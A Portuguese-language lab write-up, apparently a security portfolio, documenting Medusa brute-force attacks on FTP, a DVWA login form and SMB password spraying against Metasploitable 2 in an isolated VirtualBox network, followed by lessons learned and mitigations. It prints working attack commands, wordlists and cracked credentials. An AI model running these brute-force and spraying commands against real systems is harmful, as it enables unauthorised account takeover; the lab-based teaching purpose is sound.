🎯 Objetivos

Realizar ataques de força bruta em:

FTP

Formulários Web (DVWA)

SMB com password spraying

Utilizar o Medusa como ferramenta de auditoria.

Criar wordlists simples e personalizadas.

Documentar passos, comandos e resultados.

Analisar vulnerabilidades e sugerir mitigação.

Organizar e publicar a documentação como portfólio técnico.

🖥️ 1. Arquitetura do Ambiente
Máquinas Virtuais (VirtualBox)
Máquina	Função	Sistema	Rede
Kali Linux	Atacante	Kali 2024.x	Host-Only
Metasploitable 2	Alvo	Linux vulnerável	Host-Only
DVWA (opcional)	Alvo Web	Apache + PHP	Host-Only
Configuração da rede
Adapter 1 → Host-Only Adapter

Teste de comunicação
ping 192.168.56.101

🔐 2. Cenário 1 – Força Bruta em FTP
Wordlist utilizada

wordlist.txt

admin
123456
password
msfadmin
toor

Comando Medusa
medusa -h 192.168.56.101 -u msfadmin -P wordlist.txt -M ftp

Resultado

Credenciais encontradas:

Usuário: msfadmin
Senha: msfadmin

Validação
ftp 192.168.56.101

🌐 3. Cenário 2 – Ataque a Formulário Web (DVWA)
Variáveis identificadas via Burp Suite
username=admin
password=TESTE
Login=Login

Comando Medusa
medusa -h 192.168.56.102 -u admin -P wordlist.txt -M web-form \
  -m FORM:"login.php?Login=Login" \
  -m DENY:"Login failed" \
  -m USERVAR:"username" \
  -m PASSVAR:"password"

Resultado

Senha identificada:

password

🗂️ 4. Cenário 3 – Password Spraying em SMB
Enumeração de usuários
enum4linux -a 192.168.56.101


Exemplo de usuários encontrados:

msfadmin
user
service

Wordlist de senhas (passwords.txt)
123456
password
msfadmin

Wordlist de usuários (users.txt)
msfadmin
user
service

Comando Medusa
medusa -h 192.168.56.101 -U users.txt -P passwords.txt -M smbnt

Resultado

Credencial válida:

user:password

🧠 5. Aprendizados

Senhas fracas são o principal vetor de sucesso em força bruta.

Medusa facilita ataques automatizados em múltiplos serviços.

Enumeração é uma etapa essencial para aumentar a eficiência.

DVWA demonstra vulnerabilidades web de forma prática.

A defesa depende mais de configuração, políticas e boas práticas do que de ferramentas.

🛡️ 6. Mitigações Recomendadas
FTP

Substituir por SFTP/SSH sempre que possível.

Políticas rígidas de senha.

Fail2ban e limitação de tentativas.

Formulários Web

Captcha.

MFA.

Bloqueio de IP após tentativas falhas.

Hash seguro (bcrypt, Argon2).

SMB

Senhas fortes obrigatórias.

Monitoramento de autenticação.

Restringir SMB para redes internas.


✔️ Conclusão

Este projeto demonstrou na prática como ataques de força bruta operam e como a análise ofensiva pode auxiliar defensores a reforçar sistemas vulneráveis. Além de aprender conceitos de segurança, a construção deste laboratório oferece material útil para portfólio e para consolidar fundamentos em cibersegurança.
